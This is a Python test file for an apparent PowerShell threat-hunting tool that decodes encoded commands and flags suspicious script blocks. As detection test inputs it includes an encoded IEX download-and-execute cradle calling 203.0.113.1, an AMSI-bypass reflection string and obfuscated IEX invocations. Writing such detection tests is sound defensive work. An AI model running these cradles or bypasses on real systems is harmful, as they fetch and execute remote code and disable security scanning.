import base64, json, os, sys
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from pshunt import analyzer, cli, config

SAMPLE = os.path.join(ROOT, "samples", "scriptblock_events.jsonl")
CFG = config.load()


def b64(s):
    return base64.b64encode(s.encode("utf-16le")).decode()


def ev(script, parent="explorer.exe"):
    return {"ts": "2026-12-10T10:00:00Z", "host": "H", "user": "u", "parent": parent, "script": script}


def rules(script, parent="explorer.exe"):
    return {r for r, _ in analyzer.analyze_event(ev(script, parent), CFG)["rules"]}


def test_entropy_orders_text():
    assert analyzer.entropy("aaaaaaaa") < analyzer.entropy("Zq8!xP2#kL")


def test_decode_single_and_nested():
    inner = b64("Write-Host hi")
    assert analyzer.decode_layers("powershell -enc " + inner) == ["Write-Host hi"]
    two = analyzer.decode_layers("powershell -enc " + b64("powershell -enc " + inner))
    assert len(two) == 2 and two[-1] == "Write-Host hi"


def test_encoded_download_detected_after_decode():
    r = rules("powershell -enc " + b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.1/a')"))
    assert {"PS001", "PS002"} <= r


def test_amsi_and_reflection():
    assert "PS003" in rules("[Ref].Assembly.GetType('x.AmsiUtils')")
    assert "PS004" in rules("[System.Reflection.Assembly]::Load($b)")


def test_obfuscation_threshold():
    assert "PS005" in rules("&('I'+'E'+'X') (\"{1}{0}\" -f 'b','a')")
    assert "PS005" not in rules("Get-Process | Sort-Object CPU")


def test_benign_script_clean():
    assert rules("Get-Service | Where-Object {$_.Status -eq 'Running'}") == set()


def test_parent_only_matters_with_other_signal():
    assert "PS007" not in rules("Get-Date", "winword.exe")
    assert "PS007" in rules("powershell -enc " + b64("Write-Host hi"), "winword.exe")


def test_bad_base64_does_not_crash():
    assert analyzer.decode_layers("-enc !!!notbase64!!!!!!!!") == []


def test_sample_incidents_ranked():
    f, meta, inc = cli.run(SAMPLE, CFG)
    assert meta["events"] == 47 and meta["incidents"] == 4
    assert inc[0]["host"] in ("LAB-WS05", "LAB-WS09") and inc[0]["score"] == 100
    ws5 = [i for i in inc if i["host"] == "LAB-WS05"][0]
    assert len(ws5["events"]) == 3 and "T1562.001" in ws5["mitre"]


def test_window_splits_incidents():
    cfg = dict(CFG, window_minutes=0.5)
    _, _, inc = cli.run(SAMPLE, cfg)
    assert len([i for i in inc if i["host"] == "LAB-WS05"]) >= 2


def test_cli_exit_and_files(tmp_path):
    assert cli.main([SAMPLE, "-o", str(tmp_path)]) == 2
    assert json.loads((tmp_path / "report.json").read_text())["meta"]["incidents"] == 4
    assert (tmp_path / "report.html").exists()
